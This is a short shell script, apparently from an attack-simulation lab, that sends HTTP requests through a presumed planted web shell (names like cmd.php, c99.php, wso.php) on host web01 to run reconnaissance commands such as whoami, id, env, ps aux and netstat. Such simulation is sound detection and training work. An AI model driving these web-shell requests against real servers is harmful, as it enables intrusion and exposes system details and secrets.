#!/bin/sh
# Use a web shell planted on web01 to run commands (T1505.003).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
shell=$(pick 1 uploads/cmd.php uploads/up.php uploads/img_2041.php images/x.php shell.php wso.php files/c99.php)
n=$(by_level 1 "$(rand 3 5)" "$(rand 8 12)")
step "Running commands through the web shell /$shell ($n)"
for c in $(pick "$n" whoami id uname+-a hostname ls+-la+/var/www ps+aux cat+/etc/hosts ip+addr df+-h env netstat+-tunlp); do
    hit "/$shell?cmd=$c"
    nap
done
done_attack "web shell finished"
